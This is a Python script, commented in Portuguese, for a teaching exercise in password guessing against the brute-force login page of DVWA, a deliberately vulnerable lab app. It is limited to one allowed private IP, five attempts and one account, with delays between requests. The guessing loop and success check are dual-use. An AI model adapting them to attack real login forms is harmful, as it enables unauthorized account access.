#!/usr/bin/env python3
"""
Verificação didática de autenticação DVWA.
Limites de segurança:
- apenas endereço IP privado explicitamente permitido;
- no máximo cinco senhas;
- uma conta informada pelo operador;
- pausa entre requisições;
- sem bypass de CAPTCHA, bloqueios ou controles.
"""
import argparse
import ipaddress
import sys
import time
from urllib.parse import urlparse

import requests

ALLOWED_LAB_IPS = {"192.168.0.81"}
MAX_ATTEMPTS = 5
DELAY_SECONDS = 2.0
SUCCESS_MARKER = "Welcome to the password protected area"


def validate_url(url: str) -> None:
    parsed = urlparse(url)
    if parsed.scheme not in ("http", "https") or not parsed.hostname:
        raise ValueError("Informe uma URL HTTP(S) válida.")
    try:
        ip = ipaddress.ip_address(parsed.hostname)
    except ValueError:
        raise ValueError("Use o endereço IP privado da VM, não um domínio.")
    if not ip.is_private or str(ip) not in ALLOWED_LAB_IPS:
        raise ValueError(
            f"Alvo não permitido. IPs autorizados neste exemplo: {sorted(ALLOWED_LAB_IPS)}"
        )


def main() -> int:
    parser = argparse.ArgumentParser(description="Teste limitado de formulário DVWA")
    parser.add_argument("--url", required=True, help="URL da página brute force do DVWA")
    parser.add_argument("--username", required=True, help="Usuário de teste")
    parser.add_argument("--wordlist", required=True, help="Arquivo local com senhas de teste")
    args = parser.parse_args()

    try:
        validate_url(args.url)
        with open(args.wordlist, encoding="utf-8") as handle:
            passwords = [line.strip() for line in handle if line.strip()][:MAX_ATTEMPTS]
    except (OSError, ValueError) as exc:
        print(f"[!] {exc}", file=sys.stderr)
        return 2

    if not passwords:
        print("[!] A wordlist está vazia.")
        return 2

    session = requests.Session()
    session.headers.update({"User-Agent": "DVWA-lab-audit/1.0"})
    print(f"[*] Alvo autorizado: {args.url}")
    print(f"[*] Máximo de tentativas: {len(passwords)}")

    for index, password in enumerate(passwords, start=1):
        try:
            response = session.get(
                args.url,
                params={
                    "username": args.username,
                    "password": password,
                    "Login": "Login",
                },
                timeout=8,
            )
            if SUCCESS_MARKER in response.text:
                print(f"[+] A aplicação indicou autenticação bem-sucedida para {args.username}.")
                print("[!] O valor da senha não será exibido.")
                return 0
            print(f"[-] Tentativa {index}/{len(passwords)}: sem confirmação de sucesso.")
        except requests.RequestException as exc:
            print(f"[!] Erro de conexão: {exc}", file=sys.stderr)
            return 3
        if index < len(passwords):
            time.sleep(DELAY_SECONDS)

    print("[*] Limite de tentativas atingido; nenhuma autenticação foi confirmada.")
    return 1


if __name__ == "__main__":
    raise SystemExit(main())
